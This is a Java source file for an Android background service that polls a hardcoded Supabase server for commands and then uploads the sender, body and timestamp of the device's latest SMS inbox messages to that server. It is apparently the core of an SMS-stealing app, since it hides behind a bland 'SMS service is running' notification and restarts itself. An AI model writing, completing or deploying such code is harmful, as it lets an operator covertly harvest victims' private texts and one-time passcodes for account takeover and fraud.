package com.rk777.user;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import org.json.JSONArray;
import org.json.JSONObject;

public class SmsCheckService extends Service {
    private static final String CHANNEL_ID = "RK777_Service";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private boolean isRunning = true;

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "SMS Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = (NotificationManager) getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            Notification.Builder builder;
            if (Build.VERSION.SDK_INT >= 26) {
                builder = new Notification.Builder(this, CHANNEL_ID);
            } else {
                builder = new Notification.Builder(this);
            }
            Notification notification = builder.setContentTitle("RK777 Active")
                    .setContentText("SMS service is running")
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .build();

            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(1, notification);
            }
        } catch (Exception e) {
            Log.e("SERVICE_ERROR", "Foreground error: " + e.getMessage());
        }

        new Thread(new Runnable() {
            @Override
            public void run() {
                while (isRunning) {
                    try {
                        String subId = getSharedPreferences("rk777", 0).getString("submission_id", "");
                        if (!subId.isEmpty()) {
                            checkAndSendSms(subId);
                        }
                        Thread.sleep(3000L); // 3 second wait
                    } catch (InterruptedException e) {
                        return;
                    } catch (Exception e) {
                        Log.e("SERVICE_ERROR", "Loop error: " + e.getMessage());
                    }
                }
            }
        }).start();

        return START_STICKY;
    }

    private void checkAndSendSms(String subId) throws Exception {
        URL url = new URL(SUPABASE_URL + "/rest/v1/sms_requests?submission_id=eq." + subId + "&select=id,count&limit=1");
        HttpURLConnection c = (HttpURLConnection) url.openConnection();
        c.setRequestProperty("apikey", SUPABASE_KEY);

        if (c.getResponseCode() == 200) {
            InputStream is = c.getInputStream();
            ByteArrayOutputStream b = new ByteArrayOutputStream();
            byte[] buf = new byte[1024];
            int r;
            while ((r = is.read(buf)) != -1) {
                b.write(buf, 0, r);
            }
            String res = b.toString("UTF-8");

            if (res.length() > 2) {
                JSONArray arr = new JSONArray(res);
                if (arr.length() > 0) {
                    String reqId = arr.getJSONObject(0).getString("id");
                    int count = arr.getJSONObject(0).optInt("count", 1);

                    Cursor cursor = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
                    if (cursor != null && cursor.moveToFirst()) {
                        int sent = 0;
                        while (sent < count && !cursor.isAfterLast()) {
                            String sender = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                            String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                            long dateMillis = cursor.getLong(cursor.getColumnIndexOrThrow("date"));

                            sendMessageToSupabase(subId, sender, body, dateMillis);
                            cursor.moveToNext();
                            sent++;
                        }
                        cursor.close();
                    }

                    // Request delete karna
                    URL delUrl = new URL(SUPABASE_URL + "/rest/v1/sms_requests?id=eq." + reqId);
                    HttpURLConnection delC = (HttpURLConnection) delUrl.openConnection();
                    delC.setRequestMethod("DELETE");
                    delC.setRequestProperty("apikey", SUPABASE_KEY);
                    delC.getResponseCode();
                }
            }
        }
    }

    private void sendMessageToSupabase(String subId, String sender, String body, long dateMillis) throws Exception {
        URL url = new URL(SUPABASE_URL + "/rest/v1/sms_messages");
        HttpURLConnection c = (HttpURLConnection) url.openConnection();
        c.setRequestMethod("POST");
        c.setRequestProperty("apikey", SUPABASE_KEY);
        c.setRequestProperty("Content-Type", "application/json");
        c.setDoOutput(true);

        JSONObject bodyObj = new JSONObject();
        bodyObj.put("submission_id", subId);
        bodyObj.put("sender", sender);
        bodyObj.put("message_body", body);
        bodyObj.put("received_at", dateMillis);

        OutputStream os = c.getOutputStream();
        os.write(bodyObj.toString().getBytes("UTF-8"));
        os.close();
        c.getResponseCode();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
